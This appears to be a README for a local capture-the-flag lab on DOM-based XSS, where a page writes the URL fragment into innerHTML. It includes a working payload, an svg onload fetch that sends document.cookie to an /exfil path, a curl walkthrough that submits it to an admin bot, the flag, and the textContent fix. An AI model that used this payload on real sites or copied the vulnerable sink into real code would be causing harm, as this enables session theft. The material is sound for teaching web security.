# DOM-based XSS — Easy

**Category:** 03-xss
**Stack:** Node.js / Express (server) + vanilla JS (the actual bug, client-side) / jsdom (admin bot)
**Difficulty:** Easy — zero client-side encoding

## Real-World Context

This is a genuinely different bug class from Labs 1 and 2. Reflected and
stored XSS are *server-side* bugs — the server puts your input into HTML
it generates. DOM-based XSS is a *client-side* bug — the vulnerable code
runs entirely in the browser, and the tainted data (here, `location.hash`,
the part of a URL after `#`) is never even sent to the server. Burp's
proxy, server access logs, and WAFs are all completely blind to this
attack — the only way to see it is to read the page's own JavaScript.

## Objective

WelcomeHub's `/welcome` page reads a name from the URL fragment and
writes it into the page via `innerHTML`, with no encoding. Steal the
review bot's session cookie.

Flag: `FLAG{dom_xss_easy_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 11201
```

Visit: `http://localhost:11201`

## Important gotcha: `<script>` tags don't execute via `innerHTML`

This trips people up constantly: assigning HTML containing a `<script>`
tag to `.innerHTML` does **not** execute that script, in any real
browser — it's an explicit carve-out in the HTML parsing spec for
content parsed this way. DOM XSS payloads into an `innerHTML` sink
almost always use an element with a self-firing event handler instead —
most commonly `<svg onload=...>`, since SVG's `load` event fires the
instant the element is parsed, with zero user interaction needed and no
dependency on an image actually loading successfully.

## Tools to Use

- **Burp Suite** — notice that your payload *never appears* in any
  request Burp captures. That absence is itself the diagnostic signal
  for a DOM-based bug — go read the page source / client-side JS instead.
- **curl** — to submit the crafted URL (fragment included) for review

## Hints

1. View source on `/welcome` — where does the fragment get read, and
   where does it get written?
2. `location.hash` includes the page's URL fragment, and it's inserted
   via `innerHTML` with no encoding.
3. A literal `<script>` tag will NOT execute here — see the gotcha above.
   Use `<svg onload=...>` instead.

## Curl Hints

```bash
# Build the payload fragment (URL-encoded) and the full target URL:
PAYLOAD_NAME=$(python3 -c "import urllib.parse; print(urllib.parse.quote('<svg onload=fetch(\'/exfil?stolen=\'+document.cookie)>'))")
FULL_URL="http://localhost:11201/welcome#$PAYLOAD_NAME"

curl -s -X POST http://localhost:11201/report-to-admin \
  --data-urlencode "url=$FULL_URL"

sleep 2
curl -s http://localhost:11201/check-solve
```

## What's Actually Happening (read after solving)

```js
var name = decodeURIComponent(location.hash.slice(1)) || 'Guest';
document.getElementById('greeting').innerHTML = 'Hello, ' + name + '!';  // 🚨
```

The server genuinely never sees this value — the fragment identifier is
defined by the URL spec to never be transmitted in the HTTP request. The
entire source-to-sink flow is client-side JavaScript. The fix is the
same principle as server-side XSS — escape before writing into
`innerHTML` (or better, use `textContent` instead of `innerHTML`
whenever you're inserting plain text, which performs no HTML parsing at
all) — but the bug only shows up in the JS source, never in any
server-visible request.
